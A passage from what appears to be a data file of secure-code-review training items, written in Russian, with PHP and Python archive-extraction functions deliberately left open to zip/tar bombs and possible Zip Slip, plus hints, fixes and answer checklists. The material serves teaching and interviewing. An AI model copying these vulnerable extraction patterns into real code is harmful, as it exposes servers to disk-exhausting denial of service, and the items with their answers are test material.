// if n > remaining { return errors.New("zip bomb limit exceeded") }`,
      fixNotes:
        'Используйте io.CopyN / io.LimitReader с общим бюджетом байт на весь архив и ограничивайте максимальное число файлов в reader.File.',
      interviewChecklist: [
        'Отметить наличие защиты от Zip Slip, но отсутствие защиты от Zip Bomb',
        'Показать применение io.CopyN / io.LimitReader с общим лимитом байт',
        'Ограничить количество записей (len(reader.File))',
      ],
    },
  },
  {
    id: 'php-ziparchive-extractto-15',
    title: 'PHP (ZipArchive): Вызов extractTo() без проверки квот (Zip Bomb) и имён записей',
    language: 'php',
    category: 'file-upload-media',
    difficulty: 'junior',
    tags: ['php', 'ziparchive', 'zip-bomb', 'zip-slip', 'dos'],
    isVulnerable: true,
    vulnerableLines: [14],
    code: `<?php

function extractPluginPackage(string $zipFilePath, string $targetDirectory): void
{
    if (filesize($zipFilePath) > 10 * 1024 * 1024) {
        throw new RuntimeException('Package exceeds 10 MB upload limit');
    }

    $zip = new ZipArchive();
    if ($zip->open($zipFilePath) !== true) {
        throw new RuntimeException('Cannot open archive');
    }

    $zip->extractTo($targetDirectory);
    $zip->close();
}`,
    hints: [
      'Достаточно ли проверки filesize($zipFilePath) <= 10 MB перед $zip->extractTo()?',
      'Нет: 10 МБ сжатого архива могут распаковаться в гигабайты (Zip Bomb), а количество файлов не ограничено.',
      'Кроме того, extractTo() не проверяет симлинки и пути записей на наличие ../ (в зависимости от версии libzip).',
    ],
    explanation: {
      rootCause:
        'Проверяется только размер сжатого ZIP-файла (10 МБ), после чего $zip->extractTo() распаковывает все записи без контроля суммарного распакованного размера, числа файлов и безопасности путей/симлинков.',
      exploitation:
        'Атакующий загружает Zip Bomb размером < 10 МБ и заполняет весь диск сервера (DoS), либо при наличии уязвимых записей с ../ / симлинками выходит за пределы $targetDirectory.',
      fixCode: `// Перебирайте записи через $zip->numFiles и $zip->statIndex($i):
// 1. Ограничьте numFiles (например, <= 500) и суммарный размер распакованных данных.
// 2. Проверяйте нормализованный путь каждой записи (без ../) и читайте поток через getStream($name)
//    с подсчётом фактически прочитанных байт (fread чанками с лимитом).`,
      fixNotes:
        'Откажитесь от слепого extractTo(): проверяйте имена, лимит файлов и читайте содержимое через потоки getStream() с жёстким счётчиком распакованных байт.',
      interviewChecklist: [
        'Указать на Zip Bomb (проверен только сжатый размер filesize)',
        'Отметить необходимость проверки количества файлов и реального потока байт через getStream()',
        'Упомянуть проверку путей записей (Zip Slip) и отказ от симлинков',
      ],
    },
  },
  {
    id: 'python-tarfile-copyfileobj-bomb-16',
    title: 'Python (tarfile): Потоковая распаковка через shutil.copyfileobj без лимита размера',
    language: 'python',
    category: 'file-upload-media',
    difficulty: 'middle',
    tags: ['python', 'tarfile', 'zip-bomb', 'dos'],
    isVulnerable: true,
    vulnerableLines: [21],
    code: `import os
import shutil
import tarfile
from pathlib import Path

def unpack_tar_gz(archive_path: str, output_dir: str):
    base = Path(output_dir).resolve()
    base.mkdir(parents=True, exist_ok=True)

    with tarfile.open(archive_path, mode="r:gz") as tar:
        for member in tar.getmembers():
            if not member.isfile():
                continue
            dest = (base / member.name).resolve()
            if base not in dest.parents:
                continue
            dest.parent.mkdir(parents=True, exist_ok=True)
            src = tar.extractfile(member)
            if src is not None:
                with src, open(dest, "wb") as dst:
                    shutil.copyfileobj(src, dst)`,
    hints: [
      'Здесь проверены member.isfile() и base in dest.parents, но что насчёт размера и количества файлов?',
      'Gzip-сжатие отлично сжимает нули (~1000:1), поэтому маленький .tar.gz может распаковаться в гигабайты.',
      'shutil.copyfileobj(src, dst) копирует поток до конца без учёта квоты, а tar.getmembers() загружает все заголовки в память.',
    ],
    explanation: {
      rootCause:
        'Потоковая распаковка через shutil.copyfileobj(src, dst) не ограничивает ни размер одного файла, ни суммарный объём распакованных байт, ни максимальное число записей в архиве (DoS через tar.gz bomb).',
      exploitation:
        'Злоумышленник загружает сжатый .tar.gz файл, содержащий разреженный или заполненный нулями файл на десятки гигабайт, и полностью исчерпывает место на диске (или память через миллион записей в getmembers()).',
      fixCode: `# 1. Итерироваться лениво через for member in tar: вместо tar.getmembers() и считать число записей.
# 2. Читать src.read(CHUNK_SIZE) в цикле, проверяя суммарный счётчик распакованных байт <= MAX_TOTAL_BYTES.`,
      fixNotes:
        'Заменяйте shutil.copyfileobj на чтение чанками с общим лимитом байт и ограничивайте число записей в архиве.',
      interviewChecklist: [
        'Распознать DoS (gzip/tar bomb) в shutil.copyfileobj без квоты',
        'Указать на потребление памяти в tar.getmembers() при миллионе мелких записей',
        'Предложить цикл чтения чанками с общим счётчиком байт и лимитом файлов',
      ],
    },
  },
]
